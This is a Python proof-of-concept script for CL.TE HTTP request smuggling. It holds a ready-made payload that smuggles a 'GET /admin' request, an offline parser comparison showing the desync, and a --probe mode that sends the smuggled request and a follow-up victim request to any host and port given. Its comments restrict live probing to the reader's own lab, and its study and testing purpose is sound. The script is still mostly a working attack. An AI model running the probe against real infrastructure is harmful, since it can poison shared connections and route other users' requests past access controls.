#!/usr/bin/env python3
# LAB-ONLY: run the live probe only against a proxy chain in YOUR lab (see
# http-request-smuggling-notes-lab.yml). Never probe infrastructure you do not
# own -- a desync probe can poison shared connections for real users.
#
# What it proves: the smuggler's whole trade is that Content-Length and
# Transfer-Encoding disagree about where the body ends. Mode 1 (default) makes
# that disagreement visible offline: it parses one raw request the way a
# CL-trusting front end does and the way a TE-trusting back end does, then
# shows the request the back end will read next. Mode 2 (--probe host port)
# runs the timing technique against your lab chain and reports desync.
#
# Expected output shape:
#   == smuggling parser differential ==
#   front end (CL): body = "0\r\n\r\nGET /admin HTTP/1.1\r\n..."
#   back end  (TE): body = ""  (chunked terminator read first)
#   back end reads NEXT request: 'GET /admin HTTP/1.1\r\nHost: ...'
#   verdict: CL.TE desync -- smuggled request delivered to back end
#
# Usage:
#   python http-request-smuggling-poc.py                     # offline differential
#   python http-request-smuggling-poc.py --probe 127.0.0.1 8092

import socket
import sys
import time

# The classic CL.TE probe request: front end trusts Content-Length (6 bytes,
# "0\r\n\r\n"), back end trusts Transfer-Encoding and reads chunks until 0 --
# so everything after the "6"-sized chunk arrives as a NEW request.
RAW = (b"POST / HTTP/1.1\r\n"
       b"Host: lab.local\r\n"
       b"Content-Length: 6\r\n"
       b"Transfer-Encoding: chunked\r\n"
       b"\r\n"
       b"0\r\n"
       b"\r\n"
       b"GET /admin HTTP/1.1\r\n"
       b"Host: lab.local\r\n"
       b"X: y\r\n"
       b"\r\n")


def parse_front_cl(raw):
    # Front-end view: everything after the CL-sized body is the next request.
    head, _, rest = raw.partition(b"\r\n\r\n")
    cl = 0
    for line in head.split(b"\r\n"):
        if line.lower().startswith(b"content-length:"):
            cl = int(line.split(b":")[1])
    body = rest[:cl]
    next_req = rest[cl:]
    return body, next_req


def parse_back_te(raw):
    # Back-end view: TE wins, body is chunked, stops at the 0-chunk. Whatever
    # follows the terminator is buffered as the START of the next request.
    head, _, rest = raw.partition(b"\r\n\r\n")
    te = any(l.lower().startswith(b"transfer-encoding:")
             for l in head.split(b"\r\n"))
    if not te:
        return parse_front_cl(raw)
    pos = 0
    while True:
        nl = rest.find(b"\r\n", pos)
        if nl < 0:
            return rest[pos:], b""
        size = int(rest[pos:nl].split(b";")[0], 16)
        pos = nl + 2 + size + 2          # chunk data + its CRLF
        if size == 0:
            return b"", rest[pos:]


def probe(host, port):
    # Timing technique: smuggle a poisoned half-request, then send a victim
    # GET with a short timeout. If the front end wedges or the reply is
    # delayed/misrouted, the two parsers disagreed about a body boundary.
    try:
        s = socket.create_connection((host, port), timeout=5)
    except OSError as e:
        print("connect failed: %s" % e)
        return
    s.sendall(RAW)
    time.sleep(0.5)
    s.sendall(b"GET / HTTP/1.1\r\nHost: lab.local\r\n\r\n")
    s.settimeout(3)
    try:
        data = s.recv(4096)
        print("victim response: %d bytes -- %s"
              % (len(data), data.split(b"\r\n")[0][:60]))
        if b"/admin" in data or b"admin" in data.lower():
            print("verdict: DESYNC -- victim request routed to smuggled /admin")
        else:
            print("verdict: no obvious desync (try more probe variants)")
    except socket.timeout:
        print("verdict: TIMEOUT -- connection wedged, classic CL.TE signal")
    finally:
        s.close()


def main():
    if len(sys.argv) > 2 and sys.argv[1] == "--probe":
        probe(sys.argv[2], int(sys.argv[3]))
        return
    print("== smuggling parser differential ==")
    body_f, next_f = parse_front_cl(RAW)
    body_b, next_b = parse_back_te(RAW)
    print("front end (CL): body = %r" % body_f)
    print("back end  (TE): body = %r" % body_b)
    print("front end sends next: %r" % next_f[:40])
    print("back end reads NEXT request: %r" % next_b[:40])
    if next_b.startswith(b"GET /admin"):
        print("verdict: CL.TE desync -- smuggled request delivered to back end")
    elif next_f == next_b:
        print("verdict: parsers agree on this request (no desync)")
    else:
        print("verdict: parsers disagree -- desync candidate")


if __name__ == "__main__":
    main()
